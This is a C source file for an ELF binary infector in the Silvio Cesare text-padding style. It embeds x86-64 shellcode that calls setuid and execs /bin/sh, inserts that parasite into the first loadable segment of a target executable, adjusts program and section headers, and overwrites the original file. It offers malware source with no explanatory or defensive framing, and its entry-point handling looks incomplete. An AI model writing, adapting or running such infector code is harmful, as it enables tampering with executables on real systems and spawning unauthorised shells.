#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/types.h>
#include <fcntl.h>
#include <errno.h>
#include <elf.h>
#include <asm/unistd.h>
#include <sys/stat.h>
#include <sys/mman.h>
#include <stdint.h>
#define PAGE_SIZE 4096
#define TMP "./infected"
uint8_t *parasite = "\x48\x31\xff\xb0\x69\x0f\x05\x48\
x31\xd2\x48\xbb\xff\x2f\x62\x69\x6e\x2f\x73\x68\x48\xc1\xeb\x08\x53\x48\x89\xe7\x48\x31\xc0\x50\x57\x48\x89\xe6\xb0\x3b\x0f\x05\x6a\x01\x5f\x6a\x3c\x58\x0f\x05";
void SilvioTextInfector(char *, uint8_t *, uint8_t *, size_t, size_t);
void main(int argc, char *argv[])
{
    struct stat sb;
    int HostDescriptor = open(argv[1], O_RDWR);
    fstat(HostDescriptor, &sb);
    uint8_t *mem = mmap(NULL, sb.st_size, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE, HostDescriptor, 0);
    close(HostDescriptor);
    SilvioTextInfector(argv[1], mem, parasite, sb.st_size, 48);
}
void SilvioTextInfector(char *HostName, uint8_t *mem, uint8_t *parasite, size_t HostLength, size_t ParasiteLength)
{
    Elf64_Addr ParasiteVirtualAddress;
    uint64_t SegmentEndOffset;
    Elf64_Ehdr *ehdr = (Elf64_Ehdr *)mem;
    Elf64_Phdr *phdr = (Elf64_Phdr *)&mem[ehdr->e_phoff];
    Elf64_Shdr *shdr = (Elf64_Shdr *)&mem[ehdr->e_shoff];
    for (int i = 0; i < ehdr->e_phnum; i++)
    {
        if ((phdr[i].p_type == PT_LOAD) && (phdr[i].p_offset == 0))
        {
            SegmentEndOffset = phdr[i].p_offset + phdr[i].p_filesz;
            ParasiteVirtualAddress = phdr[i].p_vaddr + phdr[i].p_filesz;
            phdr[i].p_filesz += ParasiteLength;
            phdr[i].p_memsz += ParasiteLength;
            for (int j = i + 1; j < ehdr->e_phnum; j++)
                if (phdr[j].p_offset > phdr[i].p_offset + phdr[i].p_filesz)
                    phdr[j].p_offset += PAGE_SIZE;
        }
    }
    for (int i = 0; i < ehdr->e_shnum; i++)
    {
        if (shdr[i].sh_addr > ParasiteVirtualAddress)
            shdr[i].sh_offset += PAGE_SIZE;
        else if (shdr[i].sh_addr + shdr[i].sh_size == ParasiteVirtualAddress)
            shdr[i].sh_size += ParasiteLength;
    }
    int InfectedHostDescriptor = open(TMP, O_CREAT | O_WRONLY | O_TRUNC, S_IRUSR | S_IXUSR | S_IWUSR);
    write(InfectedHostDescriptor, mem, SegmentEndOffset);
    mem += SegmentEndOffset;
    write(InfectedHostDescriptor, parasite, ParasiteLength);
    lseek(InfectedHostDescriptor, PAGE_SIZE - ParasiteLength, SEEK_CUR);
    unsigned int LastChunkLength = HostLength - SegmentEndOffset;
    write(InfectedHostDescriptor, mem, LastChunkLength);
    rename(TMP, HostName);
    close(InfectedHostDescriptor);
}